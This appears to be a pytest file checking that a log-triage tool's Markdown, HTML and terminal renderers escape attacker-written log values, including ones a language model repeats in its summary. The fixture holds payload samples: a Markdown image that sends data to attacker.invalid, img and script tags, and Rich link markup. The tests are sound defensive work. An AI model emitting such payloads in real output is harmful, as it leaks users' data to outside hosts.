"""Markdown, HTML and terminal renderers, fed log values an attacker could have written.

Host names, account names, rule titles and field values come from the log; the model's
sentences can repeat them. None of it may turn into a link, an image, raw HTML, Rich
markup or a broken table in a rendered report.
"""

from __future__ import annotations

import copy
import io
import re
from pathlib import Path
from typing import Any

import pytest
from rich.console import Console
from tests.unit.test_ui_report_view import _report

from evtx_triage.config import Config
from evtx_triage.report.html_report import render_html
from evtx_triage.report.markdown_report import render_markdown
from evtx_triage.report.safe_text import md_code, md_escape
from evtx_triage.report.terminal import render_terminal

IMAGE = "![x](http://attacker.invalid/leak?d=secret)"
TAG = "<img src=http://attacker.invalid/x>"


@pytest.fixture
def report(config: Config, mini_csv: Path) -> dict[str, Any]:
    return _report(config, mini_csv)


@pytest.fixture
def hostile(report: dict[str, Any]) -> dict[str, Any]:
    poisoned = copy.deepcopy(report)
    group = poisoned["deterministic"]["groups"][0]
    group["host"] = f"host{IMAGE}"
    group["principal_user"] = "corp\\eve[/red]|x"
    for event in group["events"]:
        event["rule_title"] = f"rule | {TAG}"
    for group in poisoned["deterministic"]["groups"]:
        for entry in (group.get("evidence") or {}).get("entries", []):
            entry["line"] = entry["line"] + " | CommandLine=a`b``c ![y](http://attacker.invalid/z)"
    outcome = poisoned["model"]["interpretations"][0]
    outcome["what_happened"][0]["text"] = f"The model says {IMAGE} and {TAG} [/bold] ok."
    outcome["next_steps"][0]["text"] = "[link=http://attacker.invalid]click[/link]"
    poisoned["deterministic"]["ingest_errors"] = [
        {"row_id": "R000009", "line_number": 10, "reason": "all_field_info", "detail": "a | b <script>"}
    ]
    return poisoned


# --- safe_text ------------------------------------------------------------------------


def test_md_escape_disarms_links_images_and_html() -> None:
    escaped = md_escape(f"{IMAGE} {TAG} [a](b) *x* | y")
    assert "![" not in escaped and "](" not in escaped
    assert "<img" not in escaped
    assert "\\|" in escaped and "\\*x\\*" in escaped


def test_md_escape_keeps_the_text_on_one_line() -> None:
    assert "\n" not in md_escape("first\nsecond\r\nthird")


@pytest.mark.parametrize("value", ["plain", "a`b", "``", "`start", "end`", "a ``` b", ""])
def test_md_code_spans_cannot_be_closed_early(value: str) -> None:
    span = md_code(value)
    fence = re.match(r"`+", span)
    assert fence is not None
    inner = span[len(fence.group(0)) : -len(fence.group(0))]
    assert span.endswith(fence.group(0))
    # No run of exactly the fence length inside: the span ends only where it should.
    assert all(len(run) != len(fence.group(0)) for run in re.findall(r"`+", inner))


# --- Markdown -------------------------------------------------------------------------


def test_markdown_renders_hostile_values_as_text(hostile: dict[str, Any]) -> None:
    text = render_markdown(hostile)
    prose = re.sub(r"(`+).*?\1", "", text)  # code spans render literally; check everything else
    assert "![" not in prose
    assert "<img" not in prose and "<script" not in prose
    assert "attacker.invalid" in text, "the values are shown, only disarmed"


def test_markdown_tables_keep_their_columns(hostile: dict[str, Any]) -> None:
    text = render_markdown(hostile)
    for line in text.splitlines():
        if line.startswith("| R0000"):
            # event rows have five columns, the ingest error row four
            expected = 5 if line.startswith("| R000009 | 10 |") else 6
            assert len(re.findall(r"(?<!\\)\|", line)) == expected, line


def test_markdown_still_links_cited_rows(report: dict[str, Any]) -> None:
    text = render_markdown(report)
    cited = report["model"]["interpretations"][0]["what_happened"][0]["evidence"][0]
    assert f"[{cited}](#{cited.lower()})" in text
    assert f'<a id="{cited.lower()}"></a>' in text


# --- HTML -----------------------------------------------------------------------------


def test_html_escapes_everything_and_forbids_remote_loads(hostile: dict[str, Any]) -> None:
    page = render_html(hostile)
    assert "<img" not in page and "<script" not in page
    assert "&lt;img src=http://attacker.invalid/x&gt;" in page
    assert "default-src 'none'" in page
    assert "<link" not in page and "src=" not in page.replace("src=http://attacker", "")


def test_html_is_deterministic_and_complete(report: dict[str, Any]) -> None:
    first, second = render_html(report), render_html(copy.deepcopy(report))
    assert first == second
    for group in report["deterministic"]["groups"]:
        assert f'id="{group["group_id"].lower()}"' in first
    assert report["model"]["interpretations"][0]["what_happened"][0]["text"] in first


# --- terminal -------------------------------------------------------------------------


def test_terminal_survives_rich_markup_in_log_values(hostile: dict[str, Any]) -> None:
    buffer = io.StringIO()
    render_terminal(hostile, Console(file=buffer, width=200, color_system=None))
    output = buffer.getvalue()
    assert "eve[/red]" in output
    assert "[link=http://attacker.invalid]click[/link]" in output
